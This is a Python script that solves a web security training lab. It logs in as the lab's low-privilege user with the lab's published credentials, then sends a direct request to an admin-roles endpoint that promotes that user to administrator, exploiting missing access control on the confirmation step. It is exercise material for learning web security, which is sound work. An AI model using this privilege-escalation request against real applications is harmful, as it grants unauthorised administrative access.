import requests
from urllib.parse import urljoin

base_url = input("Enter lab URL: ")
# base_url = "https://0a5f00a204ed46058178b637000d00c4.web-security-academy.net/"

session = requests.Session()

login_url = urljoin(base_url, '/login')

login_data = {
    "username": "wiener",
    "password": "peter"
}
print("=" * 60)

print("Logging in as wiener")
response = session.post(login_url, data=login_data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Upgrading wiener user to administrator")
admin_upgrade_url = urljoin(base_url, '/admin-roles')

admin_upgrade_data = {
    "action": "upgrade",
    "confirmed": "true",
    "username": "wiener"
}

response = session.post(admin_upgrade_url, data=admin_upgrade_data)

print(f"Status Code: {response.status_code}")

print("=" * 60)

if "wiener (ADMIN)" in response.text:
    print("[+] User promoted successfully")
else:
    print("[-] User promotion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)